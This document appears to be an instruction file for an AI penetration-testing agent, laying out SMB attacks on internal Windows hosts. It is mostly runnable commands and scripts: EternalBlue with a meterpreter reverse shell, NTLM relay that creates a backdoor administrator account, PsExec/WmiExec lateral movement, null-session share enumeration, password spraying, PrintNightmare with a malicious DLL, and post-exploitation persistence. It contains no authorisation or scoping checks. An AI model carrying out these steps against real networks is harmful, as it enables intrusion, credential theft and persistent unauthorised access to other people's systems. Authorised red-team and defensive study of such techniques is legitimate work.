---
name: smb-attack
description: "Invoke this skill when SMB (port 445/139) is found on internal network hosts. Covers: EternalBlue (MS17-010), SMB relay attacks, PsExec/WmiExec lateral movement, anonymous share access, brute force, and PrintNightmare."
---

# smb-attack: SMB exploitation

## Quick triage — what SMB attack applies?

```bash
HOST="TARGET_IP"
# Check SMB version + vulnerabilities
nmap -p 445 --script smb-protocols,smb-security-mode,smb-vuln-ms17-010,smb-vuln-ms08-067 $HOST

# Parse: if ms17-010 VULNERABLE → EternalBlue
# if SMBv1 enabled → relay possible
# if null session → enum shares/users
# if creds available → PsExec/WmiExec/SecretsDump
```

## A. EternalBlue (MS17-010) — Windows 7/2008/2012 without patches

```bash
HOST="VULNERABLE_HOST"
LHOST="ARTEX_IP"

# Verify vulnerable
nmap -p 445 --script smb-vuln-ms17-010 $HOST | grep "VULNERABLE"

# Exploit via Metasploit
msf-exec "use exploit/windows/smb/ms17_010_eternalblue; \
  set RHOSTS $HOST; \
  set LHOST 0.0.0.0; \
  set LPORT 4444; \
  set PAYLOAD windows/x64/meterpreter/reverse_tcp; \
  run"

# After shell: invoke cred-dump + post-exploit skills
```

## B. SMB relay (no signing → NTLM relay → code exec)

```bash
# Step 1: check SMB signing disabled (required for relay)
nmap -p 445 --script smb-security-mode \
  -iL /workspace/net/live-hosts.txt | grep -B3 "message_signing: disabled"

# Step 2: find hosts with signing disabled
python3 - << 'EOF'
from impacket.smbconnection import SMBConnection
import sys

hosts = open("/workspace/net/live-hosts.txt").read().splitlines()
no_signing = []
for host in hosts:
    try:
        smb = SMBConnection(host, host, timeout=3)
        smb.login('','')
        if not smb.isSigningRequired():
            no_signing.append(host)
            print(f"[+] No signing: {host}")
        smb.logoff()
    except: pass
open("/workspace/net/no-signing.txt","w").write("\n".join(no_signing))
print(f"\n[*] {len(no_signing)} hosts without signing → relay targets")
EOF

# Step 3: set up responder (capture hashes) — see responder skill
# Step 4: relay captured NTLM to no-signing hosts
# ntlmrelayx.py -tf /workspace/net/no-signing.txt -smb2support -c "cmd /c whoami"
python3 -m impacket.examples.ntlmrelayx \
  -tf /workspace/net/no-signing.txt \
  -smb2support \
  -c "net user artex P@ssw0rd! /add && net localgroup administrators artex /add" \
  2>&1 | tee /workspace/smb/relay.log &

echo "[*] NTLM relay running — now trigger authentication (Responder, link injection, etc.)"
```

## C. PsExec / WmiExec — lateral movement with valid creds

```bash
DOMAIN="DOMAIN"
USER="Administrator"
PASS="Password123!"   # or hash: "aad3b435b51404eeaad3b435b51404ee:NTLM_HASH"
HOST="TARGET_IP"

# PsExec (creates service, noisier)
python3 -m impacket.examples.psexec \
  "$DOMAIN/$USER:$PASS@$HOST" \
  "cmd /c whoami && ipconfig"

# WmiExec (no service, quieter)
python3 -m impacket.examples.wmiexec \
  "$DOMAIN/$USER:$PASS@$HOST" \
  "cmd /c whoami"

# SMBExec (uses SMB, medium noise)
python3 -m impacket.examples.smbexec \
  "$DOMAIN/$USER:$PASS@$HOST" \
  "cmd /c net user"

# AtExec (via Task Scheduler)
python3 -m impacket.examples.atexec \
  "$DOMAIN/$USER:$PASS@$HOST" \
  "whoami > C:\\Windows\\Temp\\out.txt"
```

## D. Anonymous / guest SMB access

```bash
HOST="TARGET_IP"

# Null session enum
python3 - $HOST << 'EOF'
import sys
from impacket.smbconnection import SMBConnection
from impacket.dcerpc.v5 import transport, samr, lsad, lsat

host = sys.argv[1]
smb = SMBConnection(host, host, timeout=5)

# Try null, guest, common creds
for user, password in [('',''),('guest',''),('anonymous',''),('guest','guest')]:
    try:
        smb.login(user, password)
        print(f"[+] Login OK: user='{user}' pass='{password}'")
        
        # List shares
        for share in smb.listShares():
            name = share['shi1_netname'][:-1]
            print(f"  SHARE: {name}")
            try:
                files = smb.listPath(name, '*')
                for f in files[:10]:
                    fn = f.get_longname()
                    if fn not in ['.','..']:
                        print(f"    - {fn}")
            except Exception as e:
                print(f"    (access denied: {e})")
        smb.logoff()
        break
    except Exception as e:
        print(f"[-] {user}:{password} → {e}")
EOF
```

## E. SMB brute force

```bash
HOSTS="/workspace/net/smb-hosts.txt"
grep "445/open" /workspace/net/scan-top1000.gnmap | awk '{print $2}' > $HOSTS

# Credential spray (CAREFUL: lockout after N attempts)
python3 - << 'EOF'
from impacket.smbconnection import SMBConnection
import time

hosts = open("/workspace/net/smb-hosts.txt").read().splitlines()
# Spray ONE password at a time (avoid lockout)
spray_creds = [
    ("administrator", "Password123!"),
    ("administrator", "Welcome1"),
    ("administrator", "Company2024!"),
    ("administrator", ""),           # blank password
]

for user, password in spray_creds:
    print(f"[*] Spraying {user}:{password}")
    for host in hosts:
        try:
            smb = SMBConnection(host, host, timeout=3)
            smb.login(user, password)
            print(f"[!!!] SUCCESS: {host} {user}:{password}")
            smb.logoff()
        except Exception as e:
            if "STATUS_LOGON_FAILURE" not in str(e):
                print(f"  {host}: {e}")
    time.sleep(30)  # wait between sprays to avoid lockout
EOF
```

## F. PrintNightmare (CVE-2021-1675 / CVE-2021-34527)

```bash
HOST="TARGET_IP"
# Check if Print Spooler running
nmap -p 445 --script smb-enum-services $HOST | grep -i spooler

# Exploit via MSF
msf-exec "use exploit/windows/dcerpc/cve_2021_1675_printspooler_lpe; \
  set RHOSTS $HOST; set LHOST 0.0.0.0; set LPORT 4446; run"

# DLL-based exploit:
# 1. Create malicious DLL with msfvenom
msfvenom-gen windows exe LHOST LPORT /tmp/nightmare.dll
# 2. Host on SMB share
# python3 -m impacket.examples.smbserver SHARE /tmp/ -smb2support
# 3. Trigger via RPC
```

## G. After SMB foothold — next steps

```bash
# 1. Dump credentials (invoke cred-dump skill)
# 2. Check for more hosts to relay/pivot (invoke lateral-move skill)
# 3. If DC found: Kerberoast / AS-REP roast (invoke ad-attack skill)

# Quick pivot: add admin user and use for further access
msf-exec "sessions -i SESSION_ID; \
  execute -f cmd.exe -a '/c net user artex P@ssword1! /add && \
  net localgroup administrators artex /add'; \
  getuid"
```
